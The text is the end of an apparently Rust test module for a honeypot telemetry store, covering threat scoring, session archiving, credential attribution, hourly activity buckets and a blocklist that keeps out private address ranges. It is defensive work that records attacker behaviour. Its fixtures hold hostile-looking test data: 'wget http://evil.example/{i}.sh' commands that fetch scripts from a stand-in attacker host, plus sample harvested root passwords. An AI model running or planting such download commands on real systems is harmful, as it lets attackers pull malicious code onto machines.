        store.ingest(TelemetryEvent::CredentialHarvest(CredentialHarvestEvent {
            timestamp: Utc::now(),
            session_id: target.clone(),
            ip: ip(),
            username: "root".into(),
            password: Some("toor".into()),
            auth_method: AuthMethod::Password,
        }));
        for i in 0..3 {
            store.ingest(TelemetryEvent::CommandRun(CommandRunEvent {
                timestamp: Utc::now(),
                session_id: target.clone(),
                ip: ip(),
                command: format!("wget http://evil.example/{i}.sh"),
            }));
        }
        store.ingest(TelemetryEvent::PayloadCaptured(PayloadCapturedEvent {
            timestamp: Utc::now(),
            session_id: target.clone(),
            ip: ip(),
            source_url: Some("http://evil.example/0.sh".into()),
            sha256: "deadbeef".into(),
            size_bytes: 42,
            quarantine_path: "./quarantine/deadbeef".into(),
            file_type: PayloadFileType::Shell,
            iocs: IocFindings { ip_addresses: vec!["198.51.100.99".into()], urls: vec!["http://evil.example/0.sh".into()], ..Default::default() },
        }));
        store.ingest(TelemetryEvent::SessionEnd(SessionEndEvent {
            timestamp: Utc::now(),
            session_id: target.clone(),
            ip: ip(),
            duration_secs: 12.5,
        }));

        let (page, total) = store.sessions(None, None, false, 10, 0);
        assert_eq!(total, 1);
        let s = &page[0];
        assert_eq!(s.session_id, target.0);
        assert_eq!(s.command_count, 3);
        assert_eq!(s.payload_count, 1);
        assert_eq!(s.username.as_deref(), Some("root"));
        assert_eq!(s.duration_secs, Some(12.5));
        // 3 commands + 5 (harvested creds) + 25 (one payload) = 33
        assert_eq!(s.threat_score, 33);

        // Search matches on username and is case-insensitive.
        let (found, _) = store.sessions(Some("ROOT"), None, false, 10, 0);
        assert_eq!(found.len(), 1);
        let (none, _) = store.sessions(Some("nope"), None, false, 10, 0);
        assert!(none.is_empty());

        let rollup = store.ioc_rollup();
        assert_eq!(rollup.ip_addresses, vec!["198.51.100.99".to_string()]);
        assert_eq!(rollup.urls, vec!["http://evil.example/0.sh".to_string()]);

        let threat_ips = store.summary().top_threat_ips;
        assert_eq!(threat_ips[0].value, ip().to_string());
        assert_eq!(threat_ips[0].count, 33);

        let known = store.known_values();
        assert!(known.usernames.contains(&"root".to_string()));
        assert!(known.commands.iter().any(|c| c.starts_with("wget http://evil.example/0.sh")));
    }

    #[test]
    fn session_archive_evicts_oldest_past_cap() {
        let mut store = Store::default();
        for i in 0..(SESSION_ARCHIVE_CAP + 10) {
            store.ingest(TelemetryEvent::SessionStart(SessionStartEvent {
                timestamp: Utc::now(),
                session_id: SessionId(format!("sess{i:06}")),
                ip: ip(),
                port: 4444,
                geo: None,
            }));
        }
        let (_, total) = store.sessions(None, None, false, usize::MAX, 0);
        assert_eq!(total, SESSION_ARCHIVE_CAP);
        // The very first session archived should have been evicted.
        let (found, _) = store.sessions(Some("sess000000"), None, false, 10, 0);
        assert!(found.is_empty());
        // A recent one should still be present.
        let (found, _) = store.sessions(Some("sess000015"), None, false, 10, 0);
        assert_eq!(found.len(), 1);
    }

    /// The gateway's real event order: SSH auth finishes (CREDENTIAL_HARVEST)
    /// before the session channel opens (SESSION_START). The archive must
    /// still attribute the credentials, and the threat score must count them.
    #[test]
    fn credentials_logged_before_session_start_still_reach_the_archive() {
        let mut store = Store::default();
        let id = SessionId::new();
        store.ingest(TelemetryEvent::CredentialHarvest(CredentialHarvestEvent {
            timestamp: Utc::now(),
            session_id: id.clone(),
            ip: ip(),
            username: "root".into(),
            password: Some("hunter2".into()),
            auth_method: AuthMethod::Password,
        }));
        store.ingest(TelemetryEvent::SessionStart(SessionStartEvent {
            timestamp: Utc::now(),
            session_id: id.clone(),
            ip: ip(),
            port: 4444,
            geo: None,
        }));

        let (page, _) = store.sessions(None, None, false, 10, 0);
        assert_eq!(page[0].username.as_deref(), Some("root"));
        assert_eq!(page[0].password.as_deref(), Some("hunter2"));
        assert_eq!(page[0].threat_score, 5);
        assert!(store.pending_creds.is_empty(), "claimed credentials must not linger");
    }

    #[test]
    fn pending_credentials_for_sessions_that_never_start_are_capped() {
        let mut store = Store::default();
        for _ in 0..(PENDING_CREDS_CAP + 50) {
            store.ingest(TelemetryEvent::CredentialHarvest(CredentialHarvestEvent {
                timestamp: Utc::now(),
                session_id: SessionId::new(),
                ip: ip(),
                username: "root".into(),
                password: None,
                auth_method: AuthMethod::Password,
            }));
        }
        assert_eq!(store.pending_creds.len(), PENDING_CREDS_CAP);
        assert_eq!(store.pending_creds_order.len(), PENDING_CREDS_CAP);
    }

    #[test]
    fn hourly_buckets_are_dense_and_split_by_signal() {
        use aegis_common::{PayloadCapturedEvent, PayloadFileType};
        use chrono::Duration;

        let mut store = Store::default();
        let now = Utc::now();
        let session = SessionId::new();

        store.ingest(TelemetryEvent::SessionStart(SessionStartEvent {
            timestamp: now,
            session_id: session.clone(),
            ip: ip(),
            port: 4444,
            geo: None,
        }));
        for _ in 0..2 {
            store.ingest(TelemetryEvent::CommandRun(CommandRunEvent {
                timestamp: now,
                session_id: session.clone(),
                ip: ip(),
                command: "id".into(),
            }));
        }
        store.ingest(TelemetryEvent::CredentialHarvest(CredentialHarvestEvent {
            timestamp: now - Duration::hours(3),
            session_id: session.clone(),
            ip: ip(),
            username: "root".into(),
            password: None,
            auth_method: AuthMethod::Password,
        }));
        // Outside the 24h series, inside the 48h one.
        store.ingest(TelemetryEvent::PayloadCaptured(PayloadCapturedEvent {
            timestamp: now - Duration::hours(30),
            session_id: session.clone(),
            ip: ip(),
            source_url: None,
            sha256: "00".into(),
            size_bytes: 1,
            quarantine_path: "./quarantine/00".into(),
            file_type: PayloadFileType::Shell,
            iocs: Default::default(),
        }));

        let summary = store.summary_at(now);
        let day = &summary.hourly_activity;
        let two_days = &summary.hourly_activity_48h;
        assert_eq!(day.len(), 24, "zero-filled, not just the non-empty hours");
        assert_eq!(two_days.len(), 48);

        let current = day.last().unwrap();
        assert_eq!((current.count, current.sessions, current.commands), (3, 1, 2));
        assert_eq!(day[day.len() - 4].credentials, 1);
        assert_eq!(day.iter().map(|b| b.payloads).sum::<u64>(), 0);
        assert_eq!(two_days.iter().map(|b| b.payloads).sum::<u64>(), 1);
        assert_eq!(two_days[two_days.len() - 31].payloads, 1);
        // The 24h series is exactly the tail of the 48h one.
        assert_eq!(two_days[24].hour, day[0].hour);
    }

    #[test]
    fn active_filter_returns_only_sessions_without_an_end() {
        use aegis_common::SessionEndEvent;

        let mut store = Store::default();
        let ended = SessionId::new();
        let open = SessionId::new();
        for id in [&ended, &open] {
            store.ingest(TelemetryEvent::SessionStart(SessionStartEvent {
                timestamp: Utc::now(),
                session_id: id.clone(),
                ip: ip(),
                port: 4444,
                geo: None,
            }));
        }
        store.ingest(TelemetryEvent::SessionEnd(SessionEndEvent {
            timestamp: Utc::now(),
            session_id: ended.clone(),
            ip: ip(),
            duration_secs: 1.0,
        }));

        let (active, total) = store.sessions(None, None, true, 10, 0);
        assert_eq!(total, 1);
        assert_eq!(active[0].session_id, open.0);
        assert_eq!(store.sessions(None, None, false, 10, 0).1, 2);
    }

    #[test]
    fn blocklist_excludes_anything_that_could_be_the_operators_own_network() {
        let mut store = Store::default();
        let addrs = [
            "203.0.113.5",     // attacker — kept
            "2001:db8::1",     // attacker — kept
            "127.0.0.1",       // loopback
            "10.1.2.3",        // RFC 1918
            "192.168.1.20",    // RFC 1918
            "100.100.1.1",     // CGNAT / Tailscale
            "169.254.0.7",     // link-local
            "::1",             // v6 loopback
            "fd00::1",         // v6 unique local
            "fe80::1",         // v6 link-local
            "::ffff:10.0.0.1", // IPv4-mapped private
        ];
        for a in addrs {
            store.ingest(TelemetryEvent::CommandRun(CommandRunEvent {
                timestamp: Utc::now(),
                session_id: SessionId::new(),
                ip: a.parse().unwrap(),
                command: "id".into(),
            }));
        }
        let got: Vec<String> = store.blocklist().iter().map(|ip| ip.to_string()).collect();
        assert_eq!(got, vec!["203.0.113.5".to_string(), "2001:db8::1".to_string()]);
    }
}
